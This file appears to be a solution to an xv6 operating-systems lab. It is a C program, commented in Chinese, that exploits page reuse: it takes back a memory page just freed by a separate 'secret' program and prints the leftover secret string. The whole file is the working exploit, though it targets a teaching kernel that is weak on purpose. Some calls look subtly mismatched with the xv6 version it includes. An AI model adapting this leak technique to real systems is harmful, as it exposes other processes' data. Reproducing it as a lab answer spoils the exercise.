#include "kernel/types.h"
#include "kernel/fcntl.h"
#include "user/user.h"
#include "kernel/riscv.h"

#define PGSIZE 4096  // xv6 物理页大小

int
main(int argc, char *argv[])
{
  char *attack_page;
  int i;

  // ========== 核心步骤1：清空空闲页链表（把旧页全部占用再释放，保证链表为空）
  // 目的：让 secret 释放的页成为链表中【唯一的一页】
  for (i = 0; i < 20; i++) {
    sbrk(PGSIZE);
  }
  // 一次性释放所有页，归还到空闲链表（此时链表只有干净空页）
  sbrk(-20 * PGSIZE);

  // ========== 核心步骤2：【关键】等待 secret 运行并退出！
  // 你必须先运行 ./secret，它会申请页→写秘密→exit释放页到链表头部
  // 这里不需要代码，依靠 shell 执行顺序保证：先跑 secret，再跑 attack

  // ========== 核心步骤3：立即申请一页！抢到 secret 刚释放的秘密页
  attack_page = sbrk(PGSIZE);
  if (attack_page == (char*)-1) {
    printf(2, "attack: sbrk failed\n");
    exit(1);
  }

  // ========== 核心步骤4：遍历整页，打印秘密字符串（过滤垃圾数据）
  for (i = 0; i < PGSIZE; i++) {
    // 只打印可打印字符，遇到字符串结束符 \0 停止
    if (attack_page[i] == '\0') break;
    if (attack_page[i] >= ' ' && attack_page[i] <= '~') {
      printf(1, "%c", attack_page[i]);
    }
  }

  printf(1, "\n");
  exit(0);
}
